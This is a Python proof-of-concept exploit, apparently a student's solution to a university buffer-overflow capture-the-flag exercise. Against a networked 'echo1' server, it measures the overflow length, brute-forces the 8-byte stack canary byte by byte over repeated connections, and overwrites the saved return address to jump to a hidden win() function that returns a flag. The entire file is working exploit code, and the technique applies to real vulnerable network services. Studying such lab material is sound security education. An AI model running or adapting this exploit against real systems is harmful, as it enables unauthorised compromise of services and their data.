#!/usr/bin/env python3

########## IMPORTING MODULES ##########

import sys
import socket
import time

########## DEFINING FUNCTIONS ##########

def help_function():
	# Prints a message explaining about the script's usage
	print('PoC for exploiting \'echo1\' server.')
	print('A script created by Abhishek Mule [NEU ID: 002820216] for CY5130 SP 2024\'s Project 1 (Buffer Overflow CTF)')
	print('\nUsage: ')
	print(sys.argv[0] + ' <ECHO1 SERVER IP ADDRESS> <ECHO1 SERVER LISTENING PORT>	[CONNECTS TO ECHO1 SERVER AND PRINTS THE FLAG]')
	print(sys.argv[0] + ' -h | --help							[PRINTS THIS MENU]')

def starting_point():
	# Checks if there are 2 arguments provided (for server's IP address and listening port), or just one argument (for invoking 'help_function()')
	# Exits if improper arguments are specified 
	if len(sys.argv) != 3: 
		if (len(sys.argv) == 2) and (sys.argv[1] == '-h' or sys.argv[1] == '--help'):
			help_function()
			exit()
		else:
			print("\nERROR: Please check usage instruction.\n")
			help_function()
			exit()

	# Checks if the server is reachable, exits if it is not.
	try:
		print("<----- Checking for 'echo1' server's reachability located at " + sys.argv[1] + ":" + sys.argv[2] + " ----->\n")
		s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
		my_target = (sys.argv[1], int(sys.argv[2]))
		s.connect(my_target)
	except:
		print("[-] ERROR: Please check \"echo1\" server's reachability.\n")
		exit()
	print("[*] Connection to the server succeeded. Proceeding with the exploit.\n")

def find_buffer_length():
	# Declared an empty buffer variable
	my_buffer = b''
	my_buffer_length = len(my_buffer)

	print("<----- Starting interaction with the 'echo1' server to determine the buffer length ----->\n")

	# An unending while loop which will keep sending the data to the server until an empty response is received.
	while True:
		# Initialize connection
		s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
		my_target = (sys.argv[1], int(sys.argv[2]))
		s.connect(my_target)

		# Receive initial prompt and send NUID
		msg1 = s.recv(1024)
		s.send(b'001037548')

		# Receive the second prompt
		msg2 = s.recv(1024)

		# Send the buffer payload
		# print("[*] Sending " + str(my_buffer_length + 1) + " character(s) long response: " + '\x41' * (my_buffer_length + 1))
		s.send(b'\x41' * (my_buffer_length + 1))
		
		# Receives the response from the server
		msg3 = s.recv(1024)
		s.close() # close connection 

		# Checks if a response is received, and continues the loop.
		# In case of no response, the input has overflowed in stack canary. Hence, the loop is halted.
		if 'Request complete' in msg3.decode('utf-8'):
			# Increases the buffer length
			my_buffer_length = my_buffer_length + 1
		else:
			break

		time.sleep(0.2) # this is not to overload the server

	# Checks buffer length to validate if it has been actually found, before printing it.
	if my_buffer_length == 0:
		print('[-] Error in finding buffer length.\n')
		exit()
	else:
		my_buffer = b'\x41' * my_buffer_length
		print("[+] BUFFER LENGTH FOUND: " + str(my_buffer_length) + '\n')

	return my_buffer

def bruteforce_canary(my_buffer):
	# Declared an empty variable to store the determined canary bytes.
	identified_stackcanary = b''
	identified_stackcanary_length = len(identified_stackcanary)

	print("<----- Initiating procedure to bruteforce canary value ----->\n")

	# Using nested loop - the outer loop will iterate 8 times for each canary bytes and the inner loop will bruteforce all possible byte value (from 0x00 to 0xFF) for the particular byte number.
	# If after sending the message, we receive a 'Request complete' response from the server, that means we have overwritten the canary's byte with the original value,
	# hence determining what is the canary byte value for the iteration.

	for canary_bytenumber in range(8):
		for canary_bytevalue in range(256):
			# Initialize connection
			s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
			my_target = (sys.argv[1], int(sys.argv[2]))
			s.connect(my_target)
			
			# Receive initial prompt and send NUID
			msg1 = s.recv(1024)
			s.send(b'001037548')
			
			# Receive the second prompt
			msg2 = s.recv(1024)

			# Send buffer payload, followed by potential canary bytes
			# print('[*] Testing the value \'' + hex(canary_bytevalue) + '\' for canary\'s byte #' + str(canary_bytenumber + 1) + ' ... ' )
			s.send(my_buffer + identified_stackcanary + int.to_bytes(canary_bytevalue))
			
			# Receives the response from the server
			msg3 = s.recv(1024)
			s.close() # close connection 
			
			# If after sending the message, we receive a 'Request complete' response from the server, that means we have overwritten the canary's byte with the original value,
			# hence determining what is the canary byte value for the iteration.

			if 'Request complete' in msg3.decode('utf-8'):
				print('[+] Found byte #' + str(canary_bytenumber + 1) + ' of canary: ' + hex(canary_bytevalue))
				# Increases the canary length value
				identified_stackcanary_length = identified_stackcanary_length + 1
				# Updates the variable storing the determined canary byte values
				identified_stackcanary = identified_stackcanary + int.to_bytes(canary_bytevalue)
				break
			
			time.sleep(0.2)

	# Recheck if the canary value has been determined before printing it.
	if identified_stackcanary_length == 8:
		print('\n[+] Canary value identified: ' + ', '.join(hex(canary_bytes) for canary_bytes in identified_stackcanary) + '\n')
	else:
		print('\n[-] Error in finding canary value.\n')
		exit()

	return identified_stackcanary

def overwrite_retval(my_buffer, identified_stackcanary):
	# Address of function 'win()' in reverse order to account for endianness in memory layout.
	# 'win()' function is a method defined (but never called) in the program which reads the
	# content of 'flag.txt' in the current directory and returns it.
	return_address = b'\x2F\x15\x40\x00\x00\x00\x00\x00'

	print("<----- Initiating procedure to overwrite return address on stack ----->\n")

	# Initialize connection
	s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
	my_target = (sys.argv[1], int(sys.argv[2]))
	s.connect(my_target)

	# Receive initial prompt and send NUID
	msg1 = s.recv(1024)
	s.send(b'001037548')

	# Receive the second prompt
	msg2 = s.recv(1024)

	# Send the final payload
	# Final payload: Buffer + 8 Byte Canary + 8 Byte Padding For SFP + 8 Byte Intended Return Address Value
	s.send(my_buffer + identified_stackcanary + int.to_bytes(144) * 8 + return_address)
		
	# Receive the flag from the server
	msg3 = s.recv(1024)
	s.close() # close connection 

	# Print the 'flag.txt' content
	print('[+] HERE\'S THE FLAG:\n\n' + msg3.decode('utf-8'))

########## PART 0: INITIALIZATION & ERROR CHECKS ##########

starting_point()

########## PART 1: FINDING BUFFER LENGTH ##########

my_buffer = find_buffer_length()

########## PART 2: BRUTEFORCING CANARY VALUE ##########

identified_stackcanary = bruteforce_canary(my_buffer)

########## PART 3 START: OVERWRITING RETURN VALUE & CALLING WIN() FUNCTION ##########

overwrite_retval(my_buffer, identified_stackcanary)